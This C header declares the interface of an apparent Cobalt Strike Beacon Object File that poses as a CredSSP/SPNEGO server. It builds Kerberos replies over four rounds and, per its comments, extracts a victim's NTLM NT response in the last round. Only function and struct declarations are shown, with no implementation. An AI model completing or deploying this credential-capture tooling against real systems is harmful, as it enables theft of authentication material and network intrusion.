//dg_server.h - Server-side CredSSP/SPNEGO handling for BOF
//handles TGT-REPLY building, AP-REP processing, and round dispatching
#ifndef DG_SERVER_H
#define DG_SERVER_H

#include "beacon.h"
#include "dg_types.h"
#include "dg_buffer.h"

//server Context (persists across rounds)
typedef struct _DG_SERVER_CTX {
    //credentials
    wchar_t realm[128];
    wchar_t user[128];
    wchar_t pass[256];

    //session key from AS-REP
    int sessionEtype;
    uint8_t sessionKey[32];
    uint32_t sessionKeyLen;

    //acceptor subkey (context key for GSS wrap/unwrap)
    int acceptorEtype;
    uint8_t acceptorSubkey[32];
    uint32_t acceptorSubkeyLen;

    //mIC context
    DG_BUFFER mechlistDer;      // mechTypeList for MIC computation
    uint64_t seqNum;            // sequence number for MIC

    //tSSSP context handle (for NTLM extraction)
    ULONG_PTR tssspCtxHigh;

    //round tracking
    int currentRound;
} DG_SERVER_CTX;

//server Initialization

//initialize server context with credentials
void DgServerInit(
    DG_SERVER_CTX* ctx,
    const wchar_t* realm,
    const wchar_t* user,
    const wchar_t* pass);

//clean up server context
void DgServerFree(DG_SERVER_CTX* ctx);

//round Handlers

//process round 1: KerbTgtRequest -> TGT-REPLY
//input: TSRequest with SPNEGO NegTokenInit containing KerbTgtRequest
//output: TSRequest with SPNEGO NegTokenResp containing TGT-REPLY
BOOL DgServerRound1(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* output);

//process round 2: AP-REQ -> AP-REP
//input: TSRequest with SPNEGO NegTokenInit containing AP-REQ
//output: TSRequest with SPNEGO NegTokenResp containing AP-REP + MIC
BOOL DgServerRound2(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* output);

//process round 3: PubKeyAuth validation
//input: TSRequest with PubKeyAuth + ClientNonce
//output: TSRequest with PubKeyAuth reply
BOOL DgServerRound3(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    const DG_BUFFER* certPubKey,
    DG_BUFFER* output);

//process round 4: AuthInfo -> TSCredentials -> NTLM extraction
//input: TSRequest with AuthInfo
//output: Extracted NT response (24 bytes)
BOOL DgServerRound4(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* ntResponseOut);

//helper Functions

//extract SPNEGO token from TSRequest
BOOL DgServerExtractSpnego(
    const DG_BUFFER* tsRequest,
    DG_BUFFER* spnegoOut);

//build TSRequest with SPNEGO NegTokens
BOOL DgServerBuildTsRequestWithNego(
    const DG_BUFFER* spnego,
    DG_BUFFER* tsRequestOut);

//build TSRequest with PubKeyAuth only
BOOL DgServerBuildTsRequestWithPubKey(
    const DG_BUFFER* pubKeyAuth,
    DG_BUFFER* tsRequestOut);

//build KERB_TGT_REPLY from AS-REP
BOOL DgServerBuildTgtReply(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* asrepDer,
    const DG_BUFFER* ticketDer,
    DG_BUFFER* tgtReplyOut);

//build AP-REP with acceptor subkey
BOOL DgServerBuildApRep(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* authenticator,
    int sessEtype,
    const DG_BUFFER* sessKey,
    DG_BUFFER* apRepOut);

//compute SPNEGO MechListMIC (RFC 4121)
BOOL DgServerComputeMic(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* mechlist,
    DG_BUFFER* micOut);

//extract mechTypeList DER from round 1 SPNEGO
BOOL DgServerExtractMechlist(
    const DG_BUFFER* spnego,
    DG_BUFFER* mechlistOut);

//wrap Kerberos message in GSS InitialContextToken
BOOL DgServerWrapGssIct(
    const DG_BUFFER* krbMsg,
    uint16_t tokId,           // 0x0401 for TGT-REP, 0x0200 for AP-REP (RFC 4121)
    BOOL useU2uOid,           //tRUE for KRB5-U2U OID
    DG_BUFFER* gssOut);

//build SPNEGO NegTokenResp
BOOL DgServerBuildNegTokenResp(
    int negResult,            // 0=accept_completed, 1=accept_incomplete
    const DG_BUFFER* responseToken,    // may be NULL
    const DG_BUFFER* mechListMic,      // may be NULL
    BOOL includeSupportedMech,
    DG_BUFFER* spnegoOut);

#endif //dG_SERVER_H
